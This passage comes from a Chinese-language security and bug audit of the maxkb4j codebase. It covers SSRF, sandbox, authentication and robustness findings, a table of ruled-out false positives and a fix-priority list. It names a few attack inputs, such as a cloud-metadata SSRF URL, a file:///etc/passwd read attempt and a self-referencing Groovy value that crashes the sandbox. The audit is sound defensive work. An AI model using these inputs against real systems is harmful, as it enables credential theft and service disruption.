**触发场景**：MCP 节点配置了 2 个 server，而 `mcpTool` 属于第 2 个 → 永远路由到第 1 个服务器，返回 `tool not found` 或错误的工具结果。

**修复建议**：按 `mcpTool` 反查所属 server，或在 MCP 节点配置层强制只允许单服务器并在 UI 上明确。

**置信度**：中（需多服务器配置才显现）

---

### P2-38 MCP 服务器 URL 未校验协议与内网网段（SSRF）

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/handler/ToolValidationHandler.java:44-63`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/util/McpToolUtil.java:211-249`

```java
// ToolValidationHandler.java:49-55 —— 只要求 url 是非空字符串
Object urlObj = value.get("url");
if (!(urlObj instanceof String urlStr)) { return false; }
if (urlStr.trim().isEmpty()) { return false; }
```

**为什么是 bug**

校验只覆盖「`url` 是非空字符串」与「`type` 是 `sse` / `streamableHttp`」，**不校验 scheme，也不校验 host**。URL 随后直接交给 `SseHttpMcpTransport` / `StreamableHttpMcpTransport` 的 JDK `HttpClient` 发起请求。

**触发场景**：拥有 `TOOL_CREATE` / `TOOL_EDIT` 权限的用户把 MCP url 指向 `http://169.254.169.254/...` 或内网服务；`POST /tool/test_connection`（`ToolController.java:168-171`）还会回显连通性结果，可作为**内网探测 oracle**（端口开放/关闭的区分）。

**修复建议**：校验 scheme 仅允许 `http`/`https`，并拒绝 loopback / link-local / RFC1918 / ULA / 多播 host（与 P0-8 共用同一套地址校验工具）。

**置信度**：高

---

## 五、P3 — 低概率 / 轻微 / 依赖升级风险

### P3-1 `ChatInfo` 的 `@AllArgsConstructor` 会让集合字段初始化失效
**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/domain/dto/ChatInfo.java:13-22`
Lombok 生成的全参构造器会把 `chatRecordList` / `chatVariables` 置为 null，使字段初始值失效。当前全项目只用了手写的 2 参 / 3 参构造器（已 grep 确认），因此不可达，属隐患。
**建议**：删除 `@AllArgsConstructor`，或给两个字段加 `@Builder.Default` / 在构造器中兜底初始化。

### P3-2 `MessageConverter.lastRounds` 的乘法可能溢出
**位置**：`MessageConverter.java:116-123`
`int start = Math.max(total - rounds * 2, 0);`——`rounds` 为 `Integer.MAX_VALUE` 时 `rounds * 2` 溢出为负，`start` 变成 `total + 2`（正数），`subList` 抛 `IndexOutOfBoundsException`。
**建议**：`long` 计算或先钳制 `rounds`。

### P3-3 `R.fail` 在 i18n 键缺失时把原始键返回客户端
**位置**：`maxkb4j-common/src/main/java/com/maxkb4j/common/api/R.java:86` + `I18nUtil.java:60-64`
这是 P1-3 的放大器。**建议**：缺键时记录 warn 日志并回退到 `common.system.error`。

### P3-4 Caffeine 被显式降级到 2.9.0（2021 年版本，已停止维护）
**位置**：`pom.xml:48,76-85`
`spring-boot-starter-parent:3.5.1` 管理的是 3.2.x，此处显式覆盖为 2.9.0，而 `application.yml:32-33` 配置了 `spring.cache.type: caffeine`。已用字节码核实 Spring 6.2.8 的 `CaffeineCacheManager` / `CaffeineCache` 只引用 2.9.0 中存在的 API，且全项目**无任何 `@Cacheable` / `@CacheEvict` 使用**（`@EnableCaching` 空转），因此当前无运行时故障。
**建议**：删除 `caffeine.version` 覆盖，交由 Spring Boot 管理。

### P3-5 jsoup 1.15.3 落在 CVE-2026-71497 影响区间（前置条件当前不满足）
**位置**：`pom.xml:57,519-521`
jsoup 1.14.3 ~ 1.23.1（不含）存在 CVE-2026-71497：畸形标签名导致本应惰性的文本在序列化后变成活动标记，形成 XSS。已核实本仓库**没有任何 `Safelist` / `Jsoup.clean` 调用**（只做解析与 DOM 遍历），利用前置条件不成立，属版本滞后风险。
**建议**：升级到 1.23.1 及以上。

### P3-6 `langchain4j-http-client-jdk` 硬编码版本号，绕过统一版本属性
**位置**：`maxkb4j-service/maxkb4j-model/pom.xml:102-107`
根 pom 用 `langchain4j.version=1.22.0` 统一管理，此处写死 `1.22.0` 且冗余声明 `<scope>compile</scope>`。当前值恰好相同故无故障；下次升级 `langchain4j.version` 时会遗漏此依赖，造成 `langchain4j-core` 与 HTTP 客户端版本错配。
**建议**：改为 `${langchain4j.version}`。

### P3-7 启用了 Sonatype 快照仓库
**位置**：`pom.xml:564-576`
SNAPSHOT 构件可被发布方随时覆盖重建，是典型的供应链投毒面。当前所有直接依赖都声明了 release 版本，因此该仓库目前不会被命中。
**建议**：删除该仓库，或加 `<updatePolicy>never</updatePolicy>` 与 `<checksumPolicy>fail</checksumPolicy>`。

### P3-8 `server.error.whitelabel.enabled: true`
**位置**：`maxkb4j-start/src/main/resources/application.yml:4-5`
生产环境开启 Whitelabel 错误页会暴露 Spring Boot 版本与异常栈。
**建议**：改为 `false`。

---

### P3-9 表单默认值依赖 `Map.of` 的随机迭代顺序
**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/integration/image/ImageModelParams.java:21`、`integration/audio/TTSParams.java:22`
```java
Object defaultValue = options.values().stream().findFirst().get();
```
`Map.of(...)` 的迭代顺序由 JVM 启动时随机生成的 SALT 决定，同一份代码在不同进程/不同次重启下顺序不同。
**触发场景**：`CosyVoiceV1TTSParams.getVoiceOptions()`（10 个音色）每次重启后 `findFirst()` 可能返回不同音色；前端拿到表单后把默认值写进 `modelParamsForm`，用户不改动直接保存 → 每次服务重启后同一个模型的默认音色都可能变化。
**建议**：改用 `LinkedHashMap` 声明选项，或显式指定默认 key。

### P3-10 存量口令使用无盐 MD5 且比较非常量时间
**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/security/PasswordService.java:41`
```java
return SaSecureUtil.md5(rawPassword.toString()).equals(storedHash);
```
兼容分支用无盐 MD5 + `String.equals`（逐字符比较，理论上可通过响应时间侧信道逐字节爆破）。类注释说明新写入一律 BCrypt，但存量数据要等用户**成功登录一次**才会升级，长期不登录的账号永远停留在 MD5。
**建议**：启动时批量迁移存量 MD5（无法逆向则强制重置），或至少改用 `MessageDigest.isEqual` 做常量时间比较。

### P3-11 `HomeQuery` 的 `@NotBlank` 因缺少 `@Valid` 从不生效
**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/dto/HomeQuery.java:11-14` + `controller/HomeController.java`（9 个方法）
Spring MVC 只有在参数上标注 `@Valid` 时才触发 Bean Validation。`HomeController` 的 9 个方法全部直接接收裸 `HomeQuery`，`@NotBlank` 是装饰性的。
**建议**：给 9 个方法参数统一加 `@Valid`，并对时间跨度做上限校验。

### P3-12 权限更新接口缺少 `@Valid`，null 元素导致 NPE
**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/controller/UserResourcePermissionController.java:61,67`
`List<...>` 类型的 `@RequestBody` 加上 `@Valid` 时 Spring 才会对集合元素做级联校验；这里两者都没有。提交 `[null]` → `UserResourcePermissionServiceImpl` 第 183 行 `vo.getTargetId()` → NPE。
**建议**：改为 `List<@Valid ResourcePermissionUpdateVO>`，并在 Service 层过滤 null 元素。

### P3-13 登录验证码在锁定检查之前被消费
**位置**：`maxkb4j-service/maxkb4j-system/src/main/java/com/maxkb4j/system/service/impl/UserServiceImpl.java:156-169`
`CaptchaSessionStore.drain(session)` 先清空全部待验证验证码，`loginAttemptLimiter.checkLocked(...)` 后判锁定。
**触发场景**：用户已连续失败被锁定，此时每点一次「登录」都会先清空 session 里所有验证码再抛锁定异常 → 用户必须重新刷新验证码才能重试，多标签页下会互相清空。属体验缺陷，不构成安全绕过。
**建议**：把 `checkLocked` 提到 `drain` 之前。

### P3-14 运行时从不合并模型已保存的参数默认值
**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/service/impl/ModelProviderServiceImpl.java:35-86`
`ModelEntity.modelParamsForm` 里保存了用户在界面上配置的参数，但 `build*Model` 系列方法只使用调用方传入的 `modelParams`，从不读取 `model.getModelParamsForm()` 的默认值。另外 `buildScoringModel` 硬编码 `new JSONObject()`，`buildSTTModel` 甚至没有 null 归一化，与同文件其它方法不一致。
**触发场景**：用户在模型配置页把 temperature 设为 0.2 并保存 → 应用编排里 `buildChatModel(modelId, null)` → params 是空对象 → 用户配置完全不生效。
**建议**：在 `getModelOrThrow` 之后统一合并 `extractDefaultModelParams(model.getModelParamsForm())` 作为底层 params。

### P3-15 语音识别文本与图片 URL 被写入 INFO 日志
**位置**：`integration/audio/model/BaiLianASRRealtime.java:111`、`integration/image/model/QwenImageModel.java:166`
语音识别文本是用户原始对话内容，图片 URL 通常带签名的临时访问令牌，两者都属于敏感数据。默认 INFO 级别下会持续写入生产日志文件。
**建议**：降为 DEBUG，或只记录长度/是否为空等元信息。

### P3-16 凭证加解密失败直接抛裸 `RuntimeException`
**位置**：`maxkb4j-service/maxkb4j-model/src/main/java/com/maxkb4j/model/typehandler/ModelCredentialTypeHandler.java:38-40,69-71`
TypeHandler 里的异常会穿透 MyBatis 的结果集处理冒泡到业务层。RSA 密钥对被轮换后，库里存量的加密凭证无法解密 → 任何 `SELECT credential` 的查询都会 500，且错误信息是底层 `BadPaddingException`，管理员完全不知道是密钥不匹配。影响面是**全部模型**而非单条记录。
**建议**：解密失败时记录 warn 并返回 null，或抛出带明确文案的业务异常。

### P3-17 Ollama / XInference 使用原始 baseUrl，无默认值兜底
**位置**：`provider/OLlamaModelProvider.java:57,69,81,90`、`provider/XInferenceModelProvider.java:57,68,79,88,97`
两个 provider 都定义了返回带默认 baseUrl 的 `getModelCredential()`，但服务端构建模型时从不使用它。`OLlamaModelProvider` 的表单是 `new ModelCredentialForm(false, BaseUrl.OLLAMA)`（`showBaseUrl=false`，界面根本不显示 baseUrl 输入框），前端若不主动提交该字段，`credential.getBaseUrl()` 就是 null。
**触发场景**：Ollama 部署在其它主机时，模型会静默指向 langchain4j 的默认 `localhost:11434` 并连接失败，报错与用户配置无关。
**建议**：统一走 `StringUtils.isNotBlank(baseUrl) ? baseUrl : BaseUrl.OLLAMA` 兜底。

---

### P3-18 Webhook 响应可枚举触发器 ID 与状态
**位置**：`maxkb4j-service/maxkb4j-trigger/src/main/java/com/maxkb4j/trigger/controller/WebhookTriggerController.java:83-102`
`trigger.event.not.found` / `trigger.event.type.invalid` / `trigger.event.disabled` / `trigger.token.auth.failed` 四种可区分的返回。端点未鉴权，未携带任何 token 的攻击者即可通过响应区分「ID 不存在」/「存在但是定时类型」/「存在但被禁用」/「存在但 token 错」，从而枚举有效触发器 UUID 及其类型与启用状态。配合 **P1-22** 的 UUID 需求可降低攻击门槛。
**建议**：统一返回同一个「鉴权失败」错误，仅在 token 校验通过后才返回具体业务错误。

### P3-19 限流按 IP 且跨触发器共享，并在鉴权前计数
**位置**：`WebhookTriggerController.java:70-81`
```java
String cacheKey = clientIp + ":" + (System.currentTimeMillis() / 1000L / RATE_LIMIT_WINDOW_SECONDS);
```
key 只含 IP，不含 triggerId → 同一出口 IP（企业 NAT / 同一反代）访问触发器 A 达到 60 次/分后，触发器 B 的合法调用也会被 429。且计数在 token 校验之前，未持 token 的扫描流量会挤掉合法流量的配额。
**建议**：cacheKey 加入 triggerId，并把计数移到 token 校验之后。

### P3-20 任务级 `is_active` 字段被写入但从不被读取
**位置**：`service/impl/EventTriggerServiceImpl.java:131,206`（写）vs `service/TriggerTaskExecutor.java:55-57`（读）
`event_trigger_task.is_active` 被 `saveTrigger` 与 `batchActivateInternal` 持续维护，但 `TriggerTaskExecutor.execute` 查询时完全不过滤该字段。目前该字段与触发器级标志同值，所以暂无偏差；但一旦引入任务级启停（或历史数据中出现 `is_active=false` 的任务），被禁用的任务仍会被执行。
**建议**：查询加 `.eq(EventTriggerTaskEntity::getIsActive, true)`，或删除该冗余字段。

### P3-21 多处静默失败：任务不产生任何执行记录
**位置**：`service/TriggerTaskExecutor.java:62-91,103-105,117-118`
三条路径都会让任务「消失」：`sourceType` 非 APPLICATION/TOOL 时只 `log.warn`；应用任务 `parameter.question` 为空则整个方法空转；`reference` 配置的 `value` 不是字符串数组导致 `getObject(..., TypeReference<List<String>>)` 抛异常，此时 `executeTask(task)` 在 try 块末尾、永远不会被调用。运维在记录页看不到任何痕迹，无法发现配置错误。
**建议**：这三条路径统一调用 `saveRecord(..., TaskState.FAILURE, ...)` 落库。

### P3-22 任务 `meta` 被错误赋为触发器级 `meta`
**位置**：`service/impl/EventTriggerServiceImpl.java:135`
```java
for (EventTriggerTaskEntity item : dto.getTriggerTask()) {
    ...
    ett.setMeta(dto.getMeta());   // ← 应为 item.getMeta()
```
`EventTriggerTaskVO` 继承 `EventTriggerTaskEntity`，自带 `meta` 字段；此处却取 `dto.getMeta()`（触发器级 meta），导致任务级 meta 被静默丢弃并被触发器 meta 覆盖。疑为复制粘贴错误。
**建议**：改为 `ett.setMeta(item.getMeta())`。

### P3-23 删除触发器未级联清理任务记录
**位置**：`service/impl/EventTriggerServiceImpl.java:252-262`
`deleteTriggerInternal` 只 `removeById(id)` + 删 `event_trigger_task`。`event_trigger_task_record` 中 `trigger_id` 指向已删除触发器的行永久残留，持续增长；且记录查询接口按 triggerId 查询，孤儿数据无法被清理。
**建议**：同步删除 `event_trigger_task_record`（或改用逻辑删除 + 外键级联）。

### P3-24 `InterruptedException` 被吞掉且未恢复中断标志
**位置**：`service/TriggerTaskExecutor.java:141,155-159`
`future.get(5, TimeUnit.MINUTES)` 抛 `InterruptedException` 时被通用 `catch (Exception e)` 吞掉，`Thread.currentThread().interrupt()` 未调用。调度池线程若被中断（应用关闭、等待超时），中断标志丢失 → 后续阻塞调用无法及时退出。
**建议**：单独 catch `InterruptedException` 并恢复中断标志后 return。

### P3-25 原始异常消息落库并通过管理端 API 暴露
**位置**：`service/TriggerTaskExecutor.java:201-206` + `controller/TriggerTaskRecordController.java:39-47`
```java
meta.put("error", e.getMessage());
meta.put("errorType", e.getClass().getSimpleName());
```
`e.getMessage()` 可能包含 JDBC 连接串、内网主机名、SQL 片段、LLM API 端点等内部细节，经记录列表/详情接口返回。虽然端点有 `@SaCheckRole(ADMIN)` 保护，但最低权限管理员不应看到底层实现细节。
**建议**：只持久化错误码与 `errorType`，完整堆栈仅写日志。

---

### P3-26 `GroovySandboxPolicy.validateValue` 对自引用集合无限递归 → StackOverflowError

**位置**：`maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/sandbox/GroovySandboxPolicy.java:1102-1111`

```java
if (value instanceof Collection<?> collection) {
    for (Object item : collection) {
        validateValue(item);          // ← 无深度上限、无已访问集合
    }
} else if (value instanceof Map<?, ?> map) {
    for (Map.Entry<?, ?> entry : map.entrySet()) {
        validateValue(entry.getKey());
        validateValue(entry.getValue());
    }
}
```

**为什么是 bug**

脚本可构造自引用容器（`def l = []; l << l`）作为实参传入 → `validateValue` 无限递归 → `StackOverflowError`。该 `Error` 在 `GroovyScriptExecutor.execute` 的 `ExecutionException` 分支中只会走 `findSecurityException`（返回 null），最终被包装成普通 `RuntimeException`，`StackOverflowError` 的语义与堆栈信息全部丢失。

**修复建议**：加递归深度上限，或用 `IdentityHashMap` 记录已访问对象。

**置信度**：中

---

### P3-27 沙箱脚本可通过 `ossService.getBytes(fileId)` 读取任意 OSS 对象

**位置**
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/service/impl/ToolExecuteServiceImpl.java:108`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/provider/CustomToolHandler.java:30`
- `maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/sandbox/GroovySandboxPolicy.java:120`（`IOssService` 在类白名单）、`:271`（`getBytes` 在方法白名单）

```java
// ToolExecuteServiceImpl.java:108 —— 整个 IOssService 作为绑定变量注入脚本
GroovyScriptExecutor scriptExecutor = new GroovyScriptExecutor(
        code, initParams, Map.of("ossService", ossService));
```

**为什么是 bug**

`IOssService` 被整体注入脚本上下文，`getBytes` 又在通用方法白名单内，因此任何 Groovy 脚本都能按 `fileId` 读取 GridFS 中的**任意对象**（其他用户的知识库文档、聊天附件），绕过后续所有按用户的归属校验。

**修复建议**：改为注入一个仅限本次调用、限定 `fileId` 集合的窄接口（装饰器），而不是整个 `IOssService`。

**置信度**：中（需脚本作者或 LLM 主动利用）

---

### P3-28 `McpToolUtil.buildClient` 对 `headers` 的无检查强转

**位置**：`maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/util/McpToolUtil.java:213-217`

```java
@SuppressWarnings("unchecked")
private static McpClient buildClient(String key, JSONObject serverConfig) {
    ...
    Map<String, String> headers = new HashMap<>();
    if (serverConfig.containsKey("headers")) {
        headers = (Map<String, String>) serverConfig.get("headers");   // ← 泛型擦除，不立即失败
    }
```

**为什么是 bug**

泛型擦除使强转在运行期不立即失败。配置写成 `{"headers": {"X": 1}}` 时 value 是 `Integer`，后续 langchain4j 遍历该 map 时的隐式 `checkcast` 抛 `ClassCastException`。`forEachServerClient` 路径会吞掉该异常，但 `getMcpClient`（`McpClientExecutor` / `testConnection` 路径）不会，直接 500。

**修复建议**：逐项 `String.valueOf` 转换后再放入新 map。

**置信度**：中

---

### P3-29 `SkillsToolUtil.unzipSkill` 的 `rootFolderName` 替换可抛 StringIndexOutOfBoundsException

**位置**：`maxkb4j-service/maxkb4j-tool/src/main/java/com/maxkb4j/tool/util/SkillsToolUtil.java:74-99`

```java
// 第一轮：只有 separatorIndex > 0 的 entry 才参与推导 rootFolderName
int separatorIndex = entryName.indexOf('/');
if (separatorIndex > 0) {
    topLevelFolders.add(entryName.substring(0, separatorIndex));
} else if (!entry.isDirectory()) {
    topLevelFiles.add(entryName);
}
...
// 第二轮：对所有 entry 做 substring
if (rootFolderName != null) {
    entryName = toolId + entryName.substring(rootFolderName.length());   // ← 越界
}
```

**为什么是 bug**

`rootFolderName` 只由 `separatorIndex > 0` 的 entry 推导，而第二轮遍历会对**所有** entry 做 `substring`。既不进 `topLevelFolders`（`separatorIndex <= 0`）也不进 `topLevelFiles`（`entry.isDirectory()`）的 entry 会在第二轮触发越界。

**触发前提（较窄）**：zip 中同时存在 `ab/c`（→ `rootFolderName = "ab"`）与一个**目录项且名称不带结尾 `/`** 的根条目（如名为 `a` 的目录 entry）。按 zip 惯例目录条目名以 `/` 结尾（此时 `separatorIndex > 0`，会进 `topLevelFolders` 使 size 变为 2，`rootFolderName` 保持 null），因此只有非规范 zip 才会触发。

**修复建议**：切片前先判 `entryName.startsWith(rootFolderName)`，否则走 `Paths.get(toolId, entryName)` 分支。

**置信度**：中（触发条件窄，需非规范 zip）

---

## 六、已排除的疑似问题（避免误报）

以下问题在审计过程中被怀疑过，经字节码反编译或独立探针程序核实后确认**不是缺陷**，不计入统计：

| 疑似问题 | 排除依据 |
|---|---|
| `DocumentEntity` / `ParagraphEntity` 等实体缺少 `@TableName(autoResultMap = true)` 会导致 JSONB 字段恒为 null（曾被报为 P0：源文件下载 100% 失效、Web 文档同步静默失败、meta 被清空） | `javap` 反编译确认 `TableInfo.initResultMapIfNeed()` 在未设置 `autoResultMap` 时提前返回，`setAutoInitResultMap` 仅由 `@TableName.autoResultMap()` 喂入；**但** MyBatis 3.5.16 的 `TypeHandlerRegistry.getJdbcHandlerMap(Type)` 会沿父类链查找（`getJdbcHandlerMapForSuperclass`）。独立探针程序 `CheckTH3` 实测输出 `JSONObject => com.maxkb4j.common.typehandler.JSONBTypeHandler`、`JSONArray => JSONBTypeHandler`、`has(JSONObject)=true`、`has(JSONArray)=true`，即自动 resultType 映射**确实会**填充这些字段。**结论：原 P0 为误报。** |
| `MongoFileService.getById` 用 `Criteria.where("_id").is(String)` 查 GridFS 查不到 | 字节码核实 `GridFsTemplate.find(Query)` → `GridFsOperationsSupport.getMappedQuery` → `QueryMapper.getMappedObject`，`getIdTypeForField` 在无实体时回退到 `ObjectId.class`，`MongoConverter.convertId` 会把合法 hex 串转成 `ObjectId`。查询正确。 |
| `ModelType.getByKey` 未知 key 返回 null 会 NPE | `AbsModelProvider.isSupport` 用 `e.getModelType().equals(null)` 得 `false`，`getModelInfo` 同理返回 null 且调用方已判空。不会 NPE。 |
| `groovy 4.0.26` 与 `groovy-sandbox 4.3.2` 版本错配 | 读取本地仓库的 `org.craftercms:groovy-sandbox:4.3.2` POM，其 `org.apache.groovy:groovy` 依赖正是 `4.0.26`（`provided`）。版本一致。 |
| `org.craftercms:groovy-sandbox` 与 `org.apache.groovy:groovy-sandbox` 混淆 | 不存在该问题。 |
| `ApplicationChatRecordVO.setExecutionDetails` 把 `details` 置 null | 有意为之（前端改用 `executionDetails`），非缺陷。 |
| `WebConfig.addCorsMappings` 存在凭据 + 通配符源组合 | 空列表时直接 return 不启用 CORS，通配符时 `allowCredentials(false)`，实现正确。 |
| `SpaForwardFilter` 存在开放重定向 | canonical 地址恒由 `/admin` 或 `/chat` 前缀派生，无开放重定向。 |
| `maxkb4j-service/pom.xml:36-49` Tomcat 排除 + Undertow 引入导致双容器冲突 | 全项目仅此一处声明 `spring-boot-starter-web`，排除生效。 |
| `logback-spring.xml:52-58` 的 `EXCLUDE_FROM_INFO` Marker 过滤器 | 全项目无该 Marker 的使用点，属死配置，不影响行为。 |
| `EventTriggerTaskRecordMapper.xml` 用 `resultType` 导致 `meta` 字段恒为 null | 该结论基于「`JSONBTypeHandler` 注册的泛型是 `com.alibaba.fastjson.JSON` 而非 `JSONObject`，因此 `typeHandlerRegistry.hasTypeHandler(JSONObject.class)` 为 false」。这与本报告第六章第一行的探针实测结果**直接矛盾**——探针输出 `JSONObject => com.maxkb4j.common.typehandler.JSONBTypeHandler`、`has(JSONObject)=true`。MyBatis 的 `TypeHandlerRegistry` 会沿父类链注册（`getJdbcHandlerMapForSuperclass`），`BaseTypeHandler<JSON>` 对 `JSONObject` / `JSONArray` 两个子类均生效。**结论：误报。** |
| Webhook token 存在时序攻击 | `constantTimeEquals`（`WebhookTriggerController.java:108-115`）使用 `MessageDigest.isEqual`，空/短 token 走 `return false`，`setting.token()` 为 null 时整体 fail-closed（第 94 行）。不可绕过。 |
| Webhook 的客户端 IP 可伪造 | `WebUtil.getIP` 仅当 TCP 对端为可信代理（回环 / CIDR 白名单）时才采信 XFF / X-Real-IP，且从链右侧回溯跳过可信代理。逻辑正确。 |
| `TriggerTaskExecutor` 存在集合遍历中修改 | 第 66-85 行在 `parameter.keySet()` 遍历中只对**已存在的 key** `put`，无结构修改，不会 `ConcurrentModificationException`。 |
| `TriggerTaskExecutor` 的 `Map.of` 传 null | 第 173 行对 `parameter` 与 `response` 均做了 null 兜底，无 NPE。 |
| `NextRunTimeCalculator` 存在时区硬编码 | 全程使用 `ZoneId.systemDefault()`，`getSameDayNextWeek` / `getSameDayNextMonth` 边界处理（下月无该日取月末）正确。 |
| `saveTriggerBySource` 自调用导致 `@Transactional` 失效 | 外层方法本身已标注 `@Transactional`，事务仍然生效。 |
| `ToolController` 的 `POST /tool/pylint`（`:151-153`）无 `@SaCheckPerm` | 方法体为 `return R.data(Collections.emptyList())`，是返回空列表的桩实现，不泄露任何数据。与 P0-1 中 `FolderController` 同类——缺注解但无实际影响。 |
| Groovy 脚本可用 `path.getText()` / `path.getBytes()` / `path.withReader{}` 绕过临时目录限制读文件 | `javap` 核实 Groovy 4.0.26 的 `ResourceGroovyMethods` 只有 `File` / `URL` / `Reader` / `InputStream` 重载，**无 `Path` 重载**；项目未引入 `groovy-nio`。`PATH_MUTATING_METHODS` 对 Path 写通道的封堵完整。 |
| `new URL("file:///etc/passwd")` 可读本地文件 | `validateUrlConstruction` 限定 http/https（`GroovySandboxPolicy.java:611`），项目测试 `GroovyScriptExecutorTest.java:1825` 断言该用例被拒绝；`HttpRequestExecutor` 侧 hutool `HttpConnection.openHttp()` 强转 `HttpURLConnection`，`file:` 协议会 CCE。 |
| pgjdbc `socketFactory=ClassPathXmlApplicationContext` 构成 RCE（CVE-2022-21724） | pgjdbc 42.7.7 的 `ObjectFactory.instantiate` 含 `asSubclass(SocketFactory.class)` 校验，该链已失效。但 `Class.forName` 的副作用仍然存在，已作为 P0-7 记录。 |
| langchain4j `PromptTemplate` 的 `$` / `\` 替换注入 | `DefaultTemplate.render` 使用了 `Matcher.quoteReplacement`（字节码偏移 117），替换值中的 `$` / `\` 不会被解释。 |
| Groovy 沙箱可拿到 `Runtime` / `ProcessBuilder` / `Class.forName` / 反射 / `MetaClass` / `GroovyShell` | `DANGEROUS_METHODS` + `BLOCKED_PROPERTIES` + `isDangerousClass` + `MethodPointerExpression` / `AttributeExpression` 全禁 + 禁止导入 `java.lang.reflect` / `java.lang.invoke`，未发现绕过路径。（附注：`@CompileStatic` 未启用，沙箱完全依赖 SecureAST + 运行期白名单，属加固建议而非缺陷。） |
| `IoUtil.readToString` 资源泄漏 | `finally` 中已 `closeQuietly`，无泄漏。 |
| OSS 文件名可做路径遍历 | `MongoFileService.storeFile` 用 GridFS `ObjectId` 存储，文件名仅作元数据，不参与路径拼接。 |
| `ToolQuery` 的 `isAdmin` / `targetIds` 可被请求参数覆盖 | `dataPermissionSupport.fill` 在参数绑定之后执行并覆盖，不可注入。 |

> **关于 i18n 键数量的说明**：审计中曾出现「语言文件 205 键」「缺失 16 键」与「79 键、无缺失」两种互相矛盾的结论。原因是 `messages_*.yml` 采用**嵌套 YAML 结构**，按扁平正则解析会漏掉带引号的键（如 `"no":`）与多级路径。经按缩进还原完整点路径后重新比对，确认为：**zh_CN 与 en_US 各 79 键且完全对齐**；代码引用中真正缺失的是 P1-3 列出的 **17 个键**（其中 11 个在 `GlobalExceptionHandler`）。本报告以该结论为准。

---

## 七、修复优先级建议

1. **立即处理（安全）**
   - P0-6 SKILL 工具的 LLM 驱动任意 shell 执行（RCE）— 风险最高，建议默认关闭 shell 能力
   - P0-7 沙箱 `Sql.newInstance` 的 JDBC URL / 驱动类注入
   - P0-8 沙箱脚本 SSRF（可窃取云元数据凭据）
   - P0-1 鉴权兜底 + 补齐 5 个控制器的注解
   - P0-5 Webhook body 大小限制 + token 校验前置
   - P0-3 凭据轮换 + 默认口令改为空兜底
   - P0-2 + P2-6 SVG 存储型 XSS 链路
   - P0-4 登出撤销令牌 + 时间戳改毫秒
   - P1-26 工具单条接口 IDOR（含 `initParams` 凭据泄露）
   - P1-17 改密校验旧密码（账号接管）
   - P1-22 触发器越权覆盖（IDOR）
   - P1-20 模型更新回传明文 API Key
   - P1-10 标签越权
   - P1-18 未登录发信（开放邮件中继）
2. **本迭代内**
   - P1-3 / P1-4 / P1-5 / P1-6 异常处理体系（i18n 键、状态码、错误信息泄漏）
   - P1-7 / P1-8 工作流节点状态与条件比较
   - P1-9 ZIP 只导入第一个条目
   - P1-11 OpenAI 兼容接口上下文丢失
   - P1-19 模型 HTTP 超时单位错配
   - P1-21 文心一言不可用
   - P1-23 / P1-24 触发器任务状态误判与配置校验
   - P1-25 Groovy 单线程池被不可中断脚本占死（可用性）
   - P1-27 HTTP 工具 body / params 互斥与 GET 参数丢失（静默数据丢失）
   - P1-28 MCP 共享客户端被 `evict` 误关
3. **后续迭代**：P2 全部、P3 全部。

---

## 八、复核说明

本报告的每一条都在源码中核实过位置与代码原文。核实手段包括：直接阅读源文件、跨模块追踪调用链、`javap` 字节码反编译、独立 Java 探针程序、Node 脚本批量比对（i18n 键、控制器注解覆盖）。

**审计过程中出现并已纠正的错误结论**（保留在此以免后续重复踩坑）：

1. **i18n 键数量**：曾出现「205 键 / 缺失 16 键」与「79 键 / 无缺失」两种矛盾结论。根因是 `messages_*.yml` 为**嵌套 YAML**，扁平正则解析会漏掉带引号的键（`"no":`）与多级路径。按缩进还原完整点路径后重新比对，确认为 zh/en 各 79 键且完全对齐，代码引用中真正缺失 **17 个键**（P1-3）。
2. **`autoResultMap` P0 误报**：曾有结论称实体缺少 `@TableName(autoResultMap = true)` 会让 JSONB 字段恒为 null（源文件下载 100% 失效）。经 `javap` 与探针程序实测推翻，详见第六章。
3. **图像尺寸 Unicode 乘号**：曾有结论称 `ImageModelParams` 使用 Unicode `×`。实际该类用的是 ASCII `*`；使用 Unicode `×` 的是 `OpenAiImageModelParams`（P2-19）。报告只收录了后者。
4. **`SkillsToolUtil` 的越界切片**：初判为 P2，核实后确认触发条件是「目录条目名不带结尾 `/`」的非规范 zip（规范 zip 下 `separatorIndex > 0` 会使 `rootFolderName` 保持 null），降级为 P3-29 并写明前提。
5. **`ToolStoreController` 缺鉴权**：子代理将其单列为 P3，但该控制器已在 P0-1 的「零鉴权控制器」清单中，不重复计数。
